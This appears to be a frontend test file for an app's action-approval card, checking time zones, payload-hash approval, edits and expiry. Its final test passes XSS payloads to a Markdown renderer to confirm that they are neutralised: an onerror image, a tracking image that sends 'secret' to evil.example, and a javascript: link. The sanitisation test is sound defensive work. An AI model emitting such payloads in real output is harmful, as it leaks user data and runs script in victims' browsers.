import { QueryClient, QueryClientProvider } from '@tanstack/react-query';
import { cleanup, render, screen, waitFor } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { afterEach, beforeEach, expect, it, vi } from 'vitest';
import { ApiError } from '@pa/api-client';
import type { ActionRequest, User } from '@pa/shared-types';
import { Markdown } from '../components/Markdown';
import { api } from '../services/api';
import { useSession } from '../stores/session';
import { ActionCard } from './ActionCard';

const action: ActionRequest = {
  _id: 'a1',
  actionType: 'create_reminder',
  label: 'Create reminder',
  summary: 'Study mathematics',
  external: false,
  destructive: false,
  actionPayload: { title: 'Study mathematics', scheduledAt: '2035-03-01T12:30:00.000Z' },
  before: null,
  payloadHash: 'h'.repeat(64),
  status: 'pending_approval',
  expiresAt: '2099-01-01T00:00:00.000Z',
  approvedAt: null,
  executedAt: null,
  result: null,
  conversationId: null,
  createdAt: '2030-01-01T00:00:00.000Z',
  updatedAt: '2030-01-01T00:00:00.000Z',
};
const show = (a = action) =>
  render(
    <QueryClientProvider client={new QueryClient()}>
      <ActionCard action={a} />
    </QueryClientProvider>,
  );
beforeEach(() => useSession.setState({ user: { timezone: 'Asia/Kolkata' } as User, status: 'ready' }));
afterEach(() => {
  cleanup();
  vi.restoreAllMocks();
});

it('shows the time in the user’s zone and approves exactly what was shown', async () => {
  const approve = vi
    .spyOn(api.actions, 'approve')
    .mockResolvedValue({
      ...action,
      status: 'completed',
      updatedAt: '2031-01-01T00:00:00.000Z',
      result: { message: 'Reminder was created.' },
    });
  show();
  expect(screen.getByText(/6:00/)).toBeTruthy();
  expect(screen.getByText(/^Expires in \d+ years$/)).toBeTruthy();
  await userEvent.click(screen.getByRole('button', { name: 'Approve' }));
  expect(approve).toHaveBeenCalledWith('a1', action.payloadHash, undefined);
  await screen.findByText('Reminder was created.');
  expect(screen.queryByRole('button', { name: 'Approve' })).toBeNull();
});
it('sends the edited version', async () => {
  const approve = vi.spyOn(api.actions, 'approve').mockResolvedValue({ ...action, status: 'completed' });
  show();
  await userEvent.click(screen.getByRole('button', { name: 'Edit' }));
  const title = screen.getByLabelText('Title');
  await userEvent.clear(title);
  await userEvent.type(title, 'Algebra');
  await userEvent.click(screen.getByRole('button', { name: 'Approve changes' }));
  expect(approve.mock.calls[0]![2]).toMatchObject({ title: 'Algebra' });
});
it('keeps the card open and explains a refused approval', async () => {
  vi.spyOn(api.actions, 'approve').mockRejectedValue(new ApiError(410, 'action_expired', 'This request has expired.'));
  show();
  await userEvent.click(screen.getByRole('button', { name: 'Approve' }));
  await waitFor(() => expect(screen.getByRole('alert').textContent).toBe('This request has expired.'));
});
it('offers no approval once expired', () => {
  show({ ...action, expiresAt: '2001-01-01T00:00:00.000Z' });
  expect(screen.queryByRole('button')).toBeNull();
});
it('never renders HTML or loads remote images from a reply', () => {
  const { container } = render(
    <Markdown text={'<img src=x onerror=alert(1)> ![pixel](https://evil.example/?d=secret) [x](javascript:alert(1))'} />,
  );
  expect(container.querySelector('img')).toBeNull();
  expect(container.innerHTML).not.toContain('javascript:');
});
